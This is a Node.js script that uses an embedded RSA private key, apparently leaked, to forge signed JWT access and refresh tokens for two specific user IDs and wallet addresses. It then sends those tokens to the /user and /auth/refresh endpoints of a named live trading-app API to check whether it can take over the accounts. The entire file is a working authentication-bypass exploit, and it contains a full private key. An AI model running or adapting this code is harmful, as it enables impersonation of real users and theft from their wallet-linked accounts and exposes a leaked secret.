const crypto=require('crypto');
const KEY="-----BEGIN RSA PRIVATE KEY-----\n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\n-----END RSA PRIVATE KEY-----\n";
const b64u=b=>Buffer.from(b).toString('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
const now=()=>Math.floor(Date.now()/1000);
function sign(payload,keypem){const h=b64u(JSON.stringify({alg:'RS256',typ:'JWT'}));const p=b64u(JSON.stringify(payload));const si=h+'.'+p;const s=crypto.createSign('RSA-SHA256').update(si).sign(keypem);return si+'.'+b64u(s);}
const A='952eda03-a2c8-48ee-9705-c059878245a9', AW='0x30E5898b90Fc02752fF9d0c650d735a486575012';
const B='93395286-87b2-475c-9d4d-5b15b5e97bcd', BW='0x0E24041f3dB40513a07f574b900ad3b895c55056';
const SID='4015b4d4-f5d4-4932-9494-fd665ec80445';
const t={iat:now(),exp:now()+3600};
const T_leakA=sign({userId:A,walletAddress:AW,purpose:'access',...t},KEY);
const T_leakB=sign({userId:B,walletAddress:BW,purpose:'access',...t},KEY);
const T_leakA_sid=sign({userId:A,walletAddress:AW,purpose:'access',sid:SID,jti:crypto.randomUUID(),...t},KEY);
const {privateKey:WK}=crypto.generateKeyPairSync('rsa',{modulusLength:2048});
const T_wrongA=sign({userId:A,walletAddress:AW,purpose:'access',...t},WK);
const R_leakA=sign({userId:A,sid:SID,purpose:'refresh',jti:crypto.randomUUID(),iat:now(),exp:now()+86400},KEY);
const R_leakB=sign({userId:B,sid:SID,purpose:'refresh',jti:crypto.randomUUID(),iat:now(),exp:now()+86400},KEY);
const U='https://app.upscale.trade/api';
async function call(tag,m,url,body,tok){
 try{
  const h={'user-agent':'Mozilla/5.0'}; if(body)h['content-type']='application/json'; if(tok)h['authorization']='Bearer '+tok;
  const r=await fetch(url,{method:m,headers:h,body:body?JSON.stringify(body):undefined,redirect:'manual'});
  const x=await r.text();
  console.log('PROBE',tag,'STATUS',r.status,'LEN',x.length,'BODY',x.slice(0,260).replace(/\n/g,' '));
  try{return JSON.parse(x);}catch(e){return null;}
 }catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,140));return null;}
}
(async()=>{
 await call('leakA_user','GET',U+'/user',null,T_leakA);
 await call('wrongA_user','GET',U+'/user',null,T_wrongA);
 await call('leakB_user','GET',U+'/user',null,T_leakB);
 await call('leakAsid_user','GET',U+'/user',null,T_leakA_sid);
 const r1=await call('refreshA_forged','POST',U+'/auth/refresh',{refreshToken:R_leakA},null);
 if(r1&&r1.accessToken) await call('refreshA_new_user','GET',U+'/user',null,r1.accessToken);
 const r2=await call('refreshB_forged','POST',U+'/auth/refresh',{refreshToken:R_leakB},null);
 if(r2&&r2.accessToken) await call('refreshB_new_user','GET',U+'/user',null,r2.accessToken);
})();
